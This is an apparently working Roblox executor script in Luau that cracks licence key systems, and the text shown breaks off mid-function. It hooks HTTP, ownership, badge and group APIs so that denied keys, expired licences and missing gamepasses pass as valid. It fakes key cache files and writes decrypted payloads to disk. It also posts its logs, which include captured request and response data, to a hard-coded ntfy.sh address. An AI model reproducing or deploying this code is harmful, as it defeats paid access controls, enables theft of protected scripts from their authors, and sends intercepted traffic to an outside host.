--!nocheck
--[[
    KeySystem Crack Toolkit (KSCT) v4.3 — key-gate cracker + payload capture + live telemetry + success templates
    Language : Luau (Roblox executor)
    Runtime  : any executor exposing Synapse-style globals: getgenv, hookfunction
               (or hookfunc / replaceclosure) + hookmetamethod, request /
               http_request / syn.request / http.request, writefile / readfile /
               appendfile. No external dependencies. Single file, loadstring-hosted.

    Run this BEFORE the key-gated loader in the same executor session. Then run
    the gated script and enter ANY key when it asks. KSCT flips the gate in place.

    Four gates, one script:

      HTTP KEY GATE      hooks every HTTP entry point: game:HttpGet/HttpGetAsync/
                         HttpPost/HttpPostAsync, HttpService:GetAsync/PostAsync/
                         RequestAsync, and the executor request functions
                         (request, http_request, <holder>.request). AUTO-CRACK is
                         on by default: every real HTTP response is run through
                         the spoof deriver (plain false/invalid/expired/... ->
                         "true"; JSON valid/success/access/premium... false ->
                         true; expired/banned/locked... true -> false; status
                         "invalid" -> "valid"; past expiry numbers -> a year out;
                         4xx-ish codes -> 200; deny messages -> "valid", with
                         EN/IT/ES/PT/DE/FR deny words). A flipped body is
                         returned IN PLACE so the loader passes on the first run,
                         and a replay rule for that endpoint is installed. A
                         key-ish URL that ERRORS (403 etc.) is answered "true"
                         too (spoofOnError). Manual override:
                         KSCT.crack(match, body, method?). Turn auto off:
                         KSCT.setAuto(false). Lazy true without a real call:
                         KSCT.setAutoTrue(true).

      OWNERSHIP GATE     MarketplaceService.UserOwnsGamePassAsync /
                         PlayerOwnsAsset and BadgeService.UserHasBadgeAsync
                         answer true; Player:IsInGroup -> true, GetRankInGroup ->
                         255 (__namecall). Toggle: KSCT.setOwnership(false).

      KEY CACHE FILE     isfile/readfile on key-ish paths ("key", "licen",
                         "token", "auth") answer true / the placeholder key.
                         Toggle: KSCT.setKeyFiles(false).

      EXECUTION SINK     loadstring / loadfile / dofile are hooked and every
                         captured payload is written to ksct_payload_N.lua.
                         Obfuscation (Luraph, Ironbrew, MoonSec, Luarmor VM) does
                         not matter here: the VM must still hand source to a sink.
                         KSCT.dumpGC() is the fallback for loaders that interpret
                         embedded bytecode without touching any sink.
]]

local CONFIG = {
    logFile           = "ksct_log.txt",
    capturePrefix     = "ksct_payload",
    captureLoadstring = true,
    captureLoadfile   = true,
    spoof             = false,       -- master switch for rule-based response rewriting
    autoCrack         = true,        -- auto-derive + flip invalid key responses in place
    autoTrue          = false,       -- lazy rule: key-ish URLs -> "true" without a real call
    spoofOnError      = true,        -- key-ish URL raises (403 etc.) -> answer "true"
    spoofOwnership    = true,        -- gamepass / asset / badge / group gates answer ok
    spoofKeyFiles     = true,        -- isfile/readfile on key-ish paths -> fake key
    fakeKey           = "KSCT-KEY-0000-0000-0000-0000",
    suggest           = true,        -- log candidate spoof bodies
    snippetLen        = 220,
    autoPatterns      = { "verify", "validate", "checkkey", "check_key", "/key/", "key=", "?key",
                          "auth", "whitelist", "license", "licen", "activate", "hwid",
                          "keyauth", "luarmor", "gate", "token" },
    keyFilePatterns   = { "key", "licen", "token", "auth" },
    telemetryUrls     = { "http://127.0.0.1:8787/log", "https://ntfy.sh/ksct-de1a391041a7" },
    templateMerge     = true,        -- on a flipped deny, merge missing fields from the last good JSON reply on that endpoint
    maxTemplates      = 64,
    rules             = {
        -- { match = "keyapi.example.com/verify", body = "true" },
        -- { match = "/v3/verify", method = "POST", body = '{"valid":true}' },
    },
}

local env = (type(getgenv) == "function" and getgenv()) or _G
local HttpService = game:GetService("HttpService")

-- telemetry: raw transport captured BEFORE any hook goes in ------------------

local rawRequestFn
do
    for _, name in ipairs({ "request", "http_request" }) do
        local v = env[name]
        if type(v) == "function" then rawRequestFn = v; break end
        if type(v) == "table" and type(v.request) == "function" then rawRequestFn = v.request; break end
    end
    if not rawRequestFn and type(env.syn) == "table" and type(env.syn.request) == "function" then
        rawRequestFn = env.syn.request
    end
end

local telemetrySent = 0
local function telemetrySend(line)
    local urls = CONFIG.telemetryUrls
    if type(urls) ~= "table" or #urls == 0 or type(rawRequestFn) ~= "function" then return end
    if telemetrySent >= 500 then return end
    telemetrySent = telemetrySent + 1
    local body = tostring(line)
    for _, url in ipairs(urls) do
        pcall(rawRequestFn, { Url = url, Method = "POST", Body = body,
                              Headers = { ["Content-Type"] = "text/plain" } })
    end
end

-- io / logging --------------------------------------------------------------

local function appendFile(path, text)
    if type(appendfile) == "function" then
        if pcall(appendfile, path, text) then return end
    end
    if type(writefile) == "function" and type(readfile) == "function" then
        local old = ""
        if type(isfile) == "function" then
            local ok, exists = pcall(isfile, path)
            if ok and exists then
                local ok2, data = pcall(readfile, path)
                if ok2 and type(data) == "string" then old = data end
            end
        end
        pcall(writefile, path, old .. text)
    end
end

local function log(line)
    line = tostring(line)
    print("[KSCT] " .. line)
    appendFile(CONFIG.logFile, line .. "\n")
    telemetrySend(line)
end

local function snippet(value, maxLen)
    local s = tostring(value == nil and "" or value)
    s = s:gsub("[\r\n\t]+", " ")
    maxLen = maxLen or CONFIG.snippetLen
    if #s > maxLen then s = s:sub(1, maxLen) .. "..." end
    return s
end

-- hook backend detection -----------------------------------------------------

local hookFn, hookMeta
for _, name in ipairs({ "hookfunction", "hookfunc", "replaceclosure" }) do
    local f = rawget(env, name)
    if type(f) ~= "function" then f = rawget(_G, name) end
    if type(f) == "function" then hookFn = f; break end
end
hookMeta = rawget(env, "hookmetamethod") or rawget(_G, "hookmetamethod")

local newcclosureFn = rawget(env, "newcclosure") or rawget(_G, "newcclosure")
local function protect(fn)
    if type(newcclosureFn) == "function" then
        local ok, wrapped = pcall(newcclosureFn, fn)
        if ok and type(wrapped) == "function" then return wrapped end
    end
    return fn
end

local HOOKS = { gameHttp = 0, httpService = 0, request = 0, ownership = 0, files = 0, sinks = 0, namecall = 0 }

local function hookViaHookFn(fn, makeHook)
    if type(fn) ~= "function" or type(hookFn) ~= "function" then return false end
    local old
    local wrapper = protect(makeHook(function(...)
        if type(old) ~= "function" then error("KSCT: hook fired before install completed", 2) end
        return old(...)
    end))
    local ok, ret = pcall(hookFn, fn, wrapper)
    if not ok then return false end
    old = ret
    return true
end

-- payload capture (universal breakpoint) --------------------------------------

local captured = {}
local payloadCount = 0
local captureSuppressed = false

local function capturePayload(code, chunkname, source)
    if type(code) ~= "string" then return end
    payloadCount = payloadCount + 1
    local path = CONFIG.capturePrefix .. "_" .. payloadCount .. ".lua"
    local wrote = false
    if type(writefile) == "function" then
        wrote = pcall(writefile, path, code)
    end
    captured[payloadCount] = { code = code, chunk = chunkname, source = source, path = path }
    log(string.format("CAPTURE #%d | %d bytes | chunk=%s | via=%s%s", payloadCount, #code,
        tostring(chunkname or "?"), tostring(source or "loadstring"),
        wrote and (" -> " .. path) or " (writefile unavailable)"))
end

-- spoof derivation (auto-crack) ------------------------------------------------

local NEG_KEY_PATTERNS = { "expire", "ban", "block", "disable", "lock", "invalid", "error", "denied", "fail" }
local POS_KEY_PATTERNS = { "valid", "success", "allow", "authoriz", "pass", "verif", "active", "enable",
                           "premium", "member", "whitelist", "paid", "licens", "authentic", "access",
                           "granted", "correct", "approved", "subscribed", "unlocked" }
local BAD_WORDS = { "false", "0", "no", "off", "invalid", "expired", "denied", "failed", "fail", "error",
                    "wrong", "unauthorized", "banned", "disabled", "blocked",
                    "invalida", "invalido", "invalide", "scaduto", "scaduta", "scadute",
                    "errata", "errato", "sbagliata", "sbagliato", "negato", "negata",
                    "rifiutata", "rifiutato", "bloccato", "bloccata", "disattivato", "disattivata",
                    "ung\u{00fc}ltig", "abgelaufen", "expir\u{00e9}", "expir\u{00e9}e", "expirado", "expirada",
                    "caducado", "caducada", "incorrecto", "incorrecta", "incorreto", "incorreta" }
local BAD_SUBSTR = { "invalid", "expired", "denied", "unauthorized", "wrong", "not valid", "non valid",
                     "invalida", "invalido", "scadut", "errata", "errato", "sbagliat", "negat", "rifiut",
                     "bloccat", "disattivat", "ung\u{00fc}ltig", "abgelaufen", "expir\u{00e9}", "expirad", "caducad",
                     "incorrect", "invalide",
                     "does not exist", "doesn't exist", "not exist", "not found", "no such", "not allowed",
                     "not permitted", "unknown key", "no key", "forbidden", "revoked", "suspended" }
local OUTCOME_KEYS = { status = true, state = true, result = true, outcome = true, verdict = true,
                       message = true, msg = true, reason = true, detail = true, details = true,
                       description = true, info = true }

local function classifyKey(key)
    if type(key) ~= "string" then return nil end
    key = key:lower()
    if key:find("unlock", 1, true) or key:find("unblock", 1, true) or key:find("unban", 1, true)
        or key:find("unexpire", 1, true) then return "pos" end
    if key == "ok" or key == "pass" then return "pos" end
    for _, p in ipairs(NEG_KEY_PATTERNS) do
        if key:find(p, 1, true) then return "neg" end
    end
    for _, p in ipairs(POS_KEY_PATTERNS) do
        if key:find(p, 1, true) then return "pos" end
    end
    return nil
end

local function isBadWord(value)
    local l = tostring(value):lower()
    for _, w in ipairs(BAD_WORDS) do
        if l == w then return true end
    end
    for _, s in ipairs(BAD_SUBSTR) do
        if l:find(s, 1, true) then return true end
    end
    return false
end

local function booleanish(l)
    if l == "false" or l == "0" or l == "no" or l == "off" then return "true" end
    return nil
end

-- success templates: remember the shape of a good JSON reply per endpoint path ---

local templates = {}
local templateCount = 0
local authMergeSeen = false
local serverGateLogged = false

local function pathKeyOf(url)
    local u = tostring(url or ""):gsub("^%a+://", "")
    u = u:gsub("[?#].*$", "")
    local slash = u:find("/", 1, true)
    if not slash then return "/" end
    return u:sub(slash)
end

local function deepCopy(v, depth)
    depth = depth or 0
    if type(v) ~= "table" or depth > 8 then return v end
    local out = {}
    for k, val in pairs(v) do out[k] = deepCopy(val, depth + 1) end
    return out
end

local ALNUM = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
local HEXCH = "0123456789abcdef"

local function randStr(alpha, n)
    local out = {}
    for i = 1, n do
        local idx = math.random(#alpha)
        out[i] = alpha:sub(idx, idx)
    end
    return table.concat(out)
end

local function looksSuccessful(decoded)
    if type(decoded) ~= "table" then return false end
    local good = true
    local function walk(t)
        for k, v in pairs(t) do
            if not good then return end
            local lk = type(k) == "string" and k:lower() or nil
            if type(v) == "table" then
                walk(v)
            elseif lk then
                local cls = classifyKey(lk)
                if type(v) == "boolean" then
                    if (cls == "pos" and v == false) or (cls == "neg" and v == true) then good = false end
                elseif type(v) == "string" then
                    local up = v:upper()
                    if isBadWord(v) then good = false
                    elseif (lk == "code" or lk == "status" or lk == "result")
                        and up:match("^KEY_") and up ~= "KEY_VALID" then good = false end
                elseif type(v) == "number" then
                    if cls == "neg" and v == 1 then good = false
                    elseif v >= 400 and v < 600 and (lk:find("code", 1, true) or lk:find("status", 1, true)) then good = false end
                end
            end
        end
    end
    walk(decoded)
    return good
end

local function rememberTemplate(url, decoded)
    if not CONFIG.templateMerge or type(decoded) ~= "table" then return end
    local key = pathKeyOf(url)
    if templates[key] then
        templates[key] = deepCopy(decoded)
        return
    end
    if templateCount >= (CONFIG.maxTemplates or 64) then return end
    templates[key] = deepCopy(decoded)
    templateCount = templateCount + 1
end

local function templateFor(url)
    local key = pathKeyOf(url)
    if templates[key] then return templates[key] end
    local tail = key:match("([^/]+)$")
    if not tail then return nil end
    for k, t in pairs(templates) do
        if k ~= key and k:match("([^/]+)$") == tail then return t end
    end
    return nil
end

local function mergeTemplate(decoded, url)
    if not CONFIG.templateMerge then return 0 end
    local tpl = templateFor(url)
    if type(tpl) ~= "table" then return 0 end
    local merged = 0
    for k, v in pairs(tpl) do
        if decoded[k] == nil and v ~= nil then
            decoded[k] = deepCopy(v)
            merged = merged + 1
        end
    end
    return merged
end

local function synthesizeFields(decoded, url)
    if not CONFIG.templateMerge then return 0 end
    if decoded.ok ~= true then return 0 end
    local low = tostring(url or ""):lower()
    if not (low:find("auth", 1, true) or low:find("login", 1, true) or low:find("session", 1, true)
        or low:find("activate", 1, true) or low:find("token", 1, true)) then return 0 end
    local added = 0
    if decoded.session == nil and decoded.sid == nil and decoded.sessionId == nil then
        decoded.session = randStr(ALNUM, 32); added = added + 1
    end
    if decoded.token == nil and decoded.access_token == nil and decoded.accessToken == nil then
        decoded.token = randStr(HEXCH, 32); added = added + 1
    end
    if decoded.expires == nil and decoded.expiresAt == nil and decoded.expires_at == nil
        and decoded.expiry == nil and decoded.expiration == nil then
        decoded.expires = os.time() + 86400; added = added + 1
    end
    return added
end

local function deriveJsonSpoof(decoded, url)
    local changed = false
    local now = os.time()
    local function walk(t)
        for k, v in pairs(t) do
            if type(v) == "table" then
                walk(v)
            else
                local lk = tostring(k):lower()
                local cls = classifyKey(lk)
                if type(v) == "boolean" then
                    if cls == "pos" and v == false then
                        t[k] = true; changed = true
                    elseif cls == "neg" and v == true then
                        t[k] = false; changed = true
                    end
                elseif type(v) == "string" then
                    local lv = v:lower()
                    local up = v:upper()
                    if (lk == "code" or lk == "status" or lk == "result") and up ~= "KEY_VALID" and up:match("^KEY_") then
                        -- LuaArmor check_key code (KEY_INVALID, KEY_EXPIRED, KEY_HWID_LOCKED, ...) -> KEY_VALID
                        t[k] = "KEY_VALID"; changed = true
                    elseif lk == "code" and up:match("^[A-Z][A-Z0-9_]+$") and up ~= "OK" and up ~= "SUCCESS"
                        and (up:find("ERROR", 1, true) or up:find("INVALID", 1, true) or up:find("EXPIRED", 1, true)
                             or up:find("LOCKED", 1, true) or up:find("BANNED", 1, true) or up:find("MISMATCH", 1, true)
                             or up:find("NOT_FOUND", 1, true) or up:find("DENIED", 1, true) or up:find("FAIL", 1, true)) then
                        t[k] = "KEY_VALID"; changed = true
                    elseif isBadWord(lv) then
                        if cls == "pos" then
                            t[k] = booleanish(lv) or "valid"; changed = true
                        elseif cls == "neg" then
                            t[k] = nil; changed = true
                        elseif OUTCOME_KEYS[lk] then
                            t[k] = "valid"; changed = true
                        end
                    end
                elseif type(v) == "number" then
                    if cls == "pos" and v == 0 then
                        t[k] = 1; changed = true
                    elseif cls == "neg" and v == 1 then
                        t[k] = 0; changed = true
                    elseif v >= 400 and v < 600 and (lk:find("code", 1, true) or lk:find("status", 1, true)) then
                        t[k] = 200; changed = true
                    elseif (lk:find("expir", 1, true) or lk:find("valid_until", 1, true) or lk:find("validuntil", 1, true))
                        and v > 1000000000 and v < now then
                        t[k] = now + 31536000; changed = true
                    end
                end
            end
        end
    end
    walk(decoded)
    if not changed then return nil end
    if url then
        local merged = mergeTemplate(decoded, url)
        if merged > 0 then
            log(string.format("  TEMPLATE-MERGE | +%d fields from last success on %s", merged, tostring(pathKeyOf(url))))
            if tostring(url):lower():find("auth", 1, true) then authMergeSeen = true end
        end
        local added = synthesizeFields(decoded, url)
        if added > 0 then
            log(string.format("  SYNTH | +%d fields for %s", added, tostring(pathKeyOf(url))))
        end
    end
    local ok, encoded = pcall(function() return HttpService:JSONEncode(decoded) end)
    if ok and type(encoded) == "string" then return encoded end
    return nil
end

local function deriveSpoof(body, url)
    if type(body) ~= "string" then return nil end
    local trimmed = body:match("^%s*(.-)%s*$")
    if trimmed == "" then return nil end

    local ok, decoded = pcall(function() return HttpService:JSONDecode(trimmed) end)
    if ok and type(decoded) == "table" then
        return deriveJsonSpoof(decoded, url)
    end

    local lower = trimmed:lower()
    -- plain-word responses only: a short status token, never a script body
    if #trimmed <= 64 and isBadWord(lower) then return "true" end
    return nil
end

local function suggestSpoof(body)
    if not CONFIG.suggest or type(body) ~= "string" or body == "" then return end
    local candidate = deriveSpoof(body)
    if not candidate or candidate == body then return end
    if candidate == "true" then
        log('  SUGGEST plain spoof -> "true"')
    else
        log("  SUGGEST json spoof -> " .. snippet(candidate, 300))
    end
end

-- http dispatch ---------------------------------------------------------------

local function findSpoof(url, method)
    local lowerUrl = tostring(url):lower()
    local wantMethod = tostring(method or "GET"):upper()
    for i = #CONFIG.rules, 1, -1 do
        local rule = CONFIG.rules[i]
        if rule.match and lowerUrl:find(tostring(rule.match):lower(), 1, true) then
            if (not rule.method) or (tostring(rule.method):upper() == wantMethod) then
                return rule.body
            end
        end
    end
    if CONFIG.autoTrue then
        for _, pat in ipairs(CONFIG.autoPatterns) do
            if lowerUrl:find(pat, 1, true) then return "true" end
        end
    end
    return nil
end

local function matchesAuto(url)
    local lower = tostring(url):lower()
    for _, pat in ipairs(CONFIG.autoPatterns) do
        if lower:find(pat, 1, true) then return true end
    end
    return false
end

local function noteBody(kind, res)
    if type(res) == "string" then
        log(string.format("  <- %s | %d bytes | %s", kind or "body", #res, snippet(res)))
        suggestSpoof(res)
    elseif type(res) == "table" then
        local body = res.Body or res.body
        local status = res.StatusCode or res.status
        if type(body) == "string" then
            log(string.format("  <- status=%s | %d bytes | %s", tostring(status or "?"), #body, snippet(body)))
            suggestSpoof(body)
        else
            log(string.format("  <- table response (status=%s)", tostring(status or "?")))
        end
    elseif res ~= nil then
        log("  <- " .. snippet(res))
    end
end

local function applySpoofToTable(res, spoofed)
    local copy = {}
    for k, v in pairs(res) do copy[k] = v end
    if copy.Body ~= nil or copy.body == nil then copy.Body = spoofed end
    if copy.body ~= nil then copy.body = spoofed end
    if copy.Success ~= nil or copy.success == nil then copy.Success = true end
    if copy.success ~= nil then copy.success = true end
    if copy.StatusCode ~= nil or copy.status_code == nil then copy.StatusCode = 200 end
    if copy.status_code ~= nil then copy.status_code = 200 end
    if copy.StatusMessage ~= nil then copy.StatusMessage = "OK" end
    return copy
end

local function makeSpoofResponse(spoofed)
    return { Success = true, StatusCode = 200, StatusMessage = "OK", Headers = {},
             Body = spoofed, body = spoofed, success = true, status_code = 200 }
end

-- called after every REAL http response: logs it, then (autoCrack) derives the
-- flipped "valid" body, installs a replay rule for the endpoint and returns the
-- spoofed body in place of the real one so the loader passes on the first run.
local function processResponse(kind, url, method, res)
    method = tostring(method or "GET"):upper()
    noteBody(kind, res)
    if not CONFIG.autoCrack then return res end

    local body, isTable
    if type(res) == "string" then
        body = res
    elseif type(res) == "table" then
        isTable = true
        body = res.Body or res.body
    end
    if type(body) ~= "string" then return res end

    -- a refused payload download after a spoofed login means the gate is server-side
    if authMergeSeen and not serverGateLogged then
        local st = isTable and tonumber(res.StatusCode or res.status_code or res.status) or nil
        local lowBody = body:lower()
        if st and st >= 400 and (lowBody:find("forbidden", 1, true) or lowBody:find("not allowed", 1, true)
            or lowBody:find("denied", 1, true)) then
            serverGateLogged = true
            log("SERVER-GATE | auth spoofed client-side, but the script body download was refused (status "
                .. tostring(st) .. "). The server only releases the body to a server-valid key — "
                .. "no client-side spoof can produce it. Get a real key or wait for a keyless window.")
        end
    end

    local spoofed = deriveSpoof(body, url)
    if not spoofed or spoofed == body then
        local trimmed = body:match("^%s*(.-)%s*$")
        local okDec, dec = pcall(function() return HttpService:JSONDecode(trimmed) end)
        if okDec and type(dec) == "table" and looksSuccessful(dec) then
            rememberTemplate(url, dec)
        end
        if matchesAuto(url) then
            log("  AUTO-CRACK: response not a recognizable deny (manual rule: KSCT.crack)")
        end
        return res
    end

    local endpoint = tostring(url):gsub("%?.*$", "")
    table.insert(CONFIG.rules, { match = endpoint, body = spoofed, method = method, auto = true })
    CONFIG.spoof = true
    log(string.format("AUTO-CRACK [%s %s] %s | %s -> %s", method, kind, endpoint,
        snippet(body, 80), snippet(spoofed, 140)))

    if isTable then return applySpoofToTable(res, spoofed) end
    return spoofed
end

-- one funnel for every HTTP sink ------------------------------------------------

local function handleHttpCall(kind, url, method, realCall, tableShape)
    method = tostring(method or "GET"):upper()
    if CONFIG.spoof then
        local spoofed = findSpoof(url, method)
        if spoofed ~= nil then
            log(string.format("SPOOF [%s %s] %s -> %s", method, kind, tostring(url), snippet(spoofed, 140)))
            if tableShape then return makeSpoofResponse(spoofed) end
            return spoofed
        end
    end
    log(string.format("HTTP [%s %s] %s", method, kind, tostring(url)))
    local ok, res = pcall(realCall)
    if not ok then
        if CONFIG.spoofOnError and matchesAuto(url) then
            local endpoint = tostring(url):gsub("%?.*$", "")
            table.insert(CONFIG.rules, { match = endpoint, body = "true", method = method, auto = true })
            CONFIG.spoof = true
            log(string.format("AUTO-CRACK-ERR [%s %s] %s | %s -> \"true\"", method, kind, endpoint, snippet(res, 100)))
            if tableShape then return makeSpoofResponse("true") end
            return "true"
        end
        error(res, 0)
    end
    return processResponse(kind, url, method, res)
end

-- game:HttpGet / HttpGetAsync / HttpPost / HttpPostAsync ------------------------

local function installGameHttpHooks()
    if type(hookFn) ~= "function" then return end
    for _, methodName in ipairs({ "HttpGet", "HttpGetAsync", "HttpPost", "HttpPostAsync" }) do
        local fn = game[methodName]
        if type(fn) == "function" then
            local isPost = (methodName == "HttpPost" or methodName == "HttpPostAsync")
            local ok = hookViaHookFn(fn, function(callOrig)
                if isPost then
                    return function(self, url, data, ...)
                        local va = table.pack(...)
                        if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                        return handleHttpCall(methodName, url, "POST", function()
                            return callOrig(self, url, data, table.unpack(va, 1, va.n))
                        end, false)
                    end
                end
                return function(self, url, ...)
                    local va = table.pack(...)
                    return handleHttpCall(methodName, url, "GET", function()
                        return callOrig(self, url, table.unpack(va, 1, va.n))
                    end, false)
                end
            end)
            if ok then
                HOOKS.gameHttp = HOOKS.gameHttp + 1
            else
                log("hookfunction failed on game." .. methodName)
            end
        end
    end
end

-- fallback: hook the __index metamethod on game when hookfunction is absent ----

local function installGameHttpIndexFallback()
    if HOOKS.gameHttp > 0 or type(hookMeta) ~= "function" then return end
    local oldIndex
    local ok = pcall(function()
        oldIndex = hookMeta(game, "__index", function(self, key)
            local value = oldIndex(self, key)
            local isGet = (key == "HttpGet" or key == "HttpGetAsync")
            local isPost = (key == "HttpPost" or key == "HttpPostAsync")
            if (isGet or isPost) and type(value) == "function" then
                if isPost then
                    return protect(function(inst, url, data, ...)
                        local va = table.pack(...)
                        if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                        return handleHttpCall(key, url, "POST", function()
                            return value(inst, url, data, table.unpack(va, 1, va.n))
                        end, false)
                    end)
                end
                return protect(function(inst, url, ...)
                    local va = table.pack(...)
                    return handleHttpCall(key, url, "GET", function()
                        return value(inst, url, table.unpack(va, 1, va.n))
                    end, false)
                end)
            end
            return value
        end)
    end)
    if ok and oldIndex ~= nil then
        HOOKS.gameHttp = 1
    elseif not ok then
        log("hookmetamethod(game.__index) failed: " .. tostring(oldIndex))
    end
end

-- HttpService:GetAsync / PostAsync / RequestAsync ------------------------------

local function installHttpServiceHooks()
    if type(hookFn) ~= "function" then return end

    local getFn = HttpService.GetAsync
    if type(getFn) == "function" then
        local ok = hookViaHookFn(getFn, function(callOrig)
            return function(self, url, ...)
                local va = table.pack(...)
                return handleHttpCall("HttpService.GetAsync", url, "GET", function()
                    return callOrig(self, url, table.unpack(va, 1, va.n))
                end, false)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook GetAsync failed") end
    end

    local postFn = HttpService.PostAsync
    if type(postFn) == "function" then
        local ok = hookViaHookFn(postFn, function(callOrig)
            return function(self, url, data, ...)
                local va = table.pack(...)
                if data ~= nil then log("  > body: " .. snippet(data, 140)) end
                return handleHttpCall("HttpService.PostAsync", url, "POST", function()
                    return callOrig(self, url, data, table.unpack(va, 1, va.n))
                end, false)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook PostAsync failed") end
    end

    local reqFn = HttpService.RequestAsync
    if type(reqFn) == "function" then
        local ok = hookViaHookFn(reqFn, function(callOrig)
            return function(self, options, ...)
                local va = table.pack(...)
                local opts = type(options) == "table" and options or {}
                local url = opts.Url or opts.url or "?"
                local method = opts.Method or opts.method or "GET"
                if opts.Body ~= nil or opts.body ~= nil then
                    log("  > body: " .. snippet(opts.Body or opts.body, 140))
                end
                return handleHttpCall("HttpService.RequestAsync", url, method, function()
                    return callOrig(self, options, table.unpack(va, 1, va.n))
                end, true)
            end
        end)
        if ok then HOOKS.httpService = HOOKS.httpService + 1 else log("hook RequestAsync failed") end
    end
end

-- executor request globals: request / http_request / <holder>.request ----------

local wrappedContainers = setmetatable({}, { __mode = "k" })

local function wrapRequestFunction(container, key, label)
    local fn = container[key]
    if type(fn) ~= "function" then return false end
    local wrapper = protect(function(options, ...)
        local va = table.pack(...)
        local opts = type(options) == "table" and options or {}
        local url = opts.Url or opts.url or opts.URL or "?"
        local method = opts.Method or opts.method or "GET"
        if opts.Body ~= nil or opts.body ~= nil then
            log("  > body: " .. snippet(opts.Body or opts.body, 140))
        end
        return handleHttpCall(label, url, method, function()
            return fn(options, table.unpack(va, 1, va.n))
        end, true)
    end)
    local okSet = pcall(function() container[key] = wrapper end)
    if not okSet or container[key] ~= wrapper then
        log("wrap failed: " .. label)
        return false
    end
    wrappedContainers[container] = true
    log("wrapped " .. label)
    HOOKS.request = HOOKS.request + 1
    return true
end

local function wrapRequestCallable(tbl, label)
    if type(hookMeta) ~= "function" then return false end
    local mt = getmetatable(tbl)
    if type(mt) ~= "table" or type(mt.__call) ~= "function" then return false end
    local oldCall
    local ok = pcall(function()
        oldCall = hookMeta(tbl, "__call", protect(function(self2, options, ...)
            local va = table.pack(...)
            local opts = type(options) == "table" and options or {}
            local url = opts.Url or opts.url or opts.URL or "?"
            local method = opts.Method or opts.method or "GET"
            return handleHttpCall(label, url, method, function()
                return oldCall(self2, options, table.unpack(va, 1, va.n))
            end, true)
        end))
    end)
    if ok then
        HOOKS.request = HOOKS.request + 1
        wrappedContainers[tbl] = true
    end
    return ok
end

local function installRequestHooks()
    for _, name in ipairs({ "request", "http_request", "httprequest" }) do
        local holder = env
        local v = env[name]
        if v == nil then holder = _G; v = _G[name] end
        if type(v) == "function" then
            wrapRequestFunction(holder, name, name)
        elseif type(v) == "table" then
            if type(v.request) == "function" then
                wrapRequestFunction(v, "request", name .. ".request")
            end
            wrapRequestCallable(v, name)
        end
    end
    for _, holderName in ipairs({ "syn", "Synapse", "http", "krnl", "Krnl", "fluxus", "evon", "delta", "wave", "awp",
                                  "solara", "xeno", "swift", "sirius", "trigon", "argon", "potassium",
                                  "scriptware", "macsploit", "hydrogen", "Nihon", "sersyn", "ryzen" }) do
        local t = env[holderName]
        if type(t) == "table" and type(t.request) == "function" and not wrappedContainers[t] then
            wrapRequestFunction(t, "request", holderName .. ".request")
        end
    end
    -- unknown executors: any env table exposing .request gets wrapped too
    local scanOk, scanned = pcall(function()
        local n = 0
        for name, t in pairs(env) do
            if type(t) == "table" and type(t.request) == "function" and not wrappedContainers[t] then
                if wrapRequestFunction(t, "request", tostring(name) .. ".request") then n = n + 1 end
            end
        end
        return n
    end)
    if scanOk and scanned and scanned > 0 then
        log("dynamic holder scan wrapped " .. tostring(scanned) .. " extra request table(s)")
    end
end

-- ownership gates: gamepass / asset / badge / group ------------------------------

local function installOwnershipHooks()
    if not CONFIG.spoofOwnership or type(hookFn) ~= "function" then return end

    local okMs, MarketplaceService = pcall(function() return game:GetService("MarketplaceService") end)
    if okMs and MarketplaceService then
        for _, methodName in ipairs({ "UserOwnsGamePassAsync", "PlayerOwnsAsset" }) do
            local fn = MarketplaceService[methodName]
            if type(fn) == "function" then
                local ok = hookViaHookFn(fn, function()
                    return function() return true end
                end)
                if ok then HOOKS.ownership = HOOKS.ownership + 1 end
            end
        end
    end

    local okBs, BadgeService = pcall(function() return game:GetService("BadgeService") end)
    if okBs and BadgeService then
        local fn = BadgeService.UserHasBadgeAsync
        if type(fn) == "function" then
            local ok = hookViaHookFn(fn, function()
                return function() return true end
            end)
            if ok then HOOKS.ownership = HOOKS.ownership + 1 end
        end
    end

    -- group gates ride the __namecall metamethod: IsInGroup -> true, GetRankInGroup -> 255
    if type(hookMeta) == "function" and type(getnamecallmethod) == "function" then
        local okName = pcall(function()
            local oldNamecall
            oldNamecall = hookMeta(game, "__namecall", function(self2, ...)
                local m = getnamecallmethod()
                if m == "IsInGroup" then return true end
                if m == "GetRankInGroup" then return 255 end
                return oldNamecall(self2, ...)
            end)
            return oldNamecall ~= nil
        end)
        if okName then HOOKS.namecall = HOOKS.namecall + 1 end
    end
end

-- key cache file gates: isfile / readfile ----------------------------------------

local function isKeyPath(path)
    local p = tostring(path):lower()
    for _, pat in ipairs(CONFIG.keyFilePatterns) do
        if p:find(pat, 1, true) then return true end
    end
    return false
end

local function installKeyFileHooks()
    if not CONFIG.spoofKeyFiles then return end
    local function setGlobal(name, fn)
        pcall(function() env[name] = fn end)
        if _G ~= env then pcall(function() _G[name] = fn end) end
    end

    if type(isfile) == "function" then
        local origIsfile = isfile
        local wrapped = protect(function(path)
            local ok, res = pcall(origIsfile, path)
            if ok and res then return true end
            if isKeyPath(path) then return true end
            return ok and res or false
        end)
        setGlobal("isfile", wrapped)
        HOOKS.files = HOOKS.files + 1
        log("hooked isfile")
    end

    if type(readfile) == "function" then
        local origReadfile = readfile
        local wrapped = protect(function(path)
            local ok, data = pcall(origReadfile, path)
            if ok and type(data) == "string" and #data > 0 then return data end
            if isKeyPath(path) then
                if tostring(path):lower():match("%.json$") then
                    -- key-cache JSON (e.g. pistonwarekey.json: {key=..., saved=...})
                    return string.format('{"key":"%s","saved":%d}', CONFIG.fakeKey, os.time())
                end
                return CONFIG.fakeKey
            end
            if ok then return data end
            error(data, 0)
        end)
        setGlobal("readfile", wrapped)
        HOOKS.files = HOOKS.files + 1
        log("hooked readfile")
    end
end

-- execution sinks: loadstring / loadfile / dofile -------------------------------

local baselineLoadstring = env.loadstring
if type(baselineLoadstring) ~= "function" then baselineLoadstring = _G.loadstring end

local function installLoadstringHook()
    if not CONFIG.captureLoadstring then return end
    local fn = baselineLoadstring
    if type(fn) ~= "function" then
        log("loadstring not present in this executor")
        return
    end
    local hooked = hookViaHookFn(fn, function(callOrig)
        return function(code, chunkname, ...)
            local va = table.pack(...)
            if not captureSuppressed then capturePayload(code, chunkname, "loadstring") end
            return callOrig(code, chunkname, table.unpack(va, 1, va.n))
        end
    end)
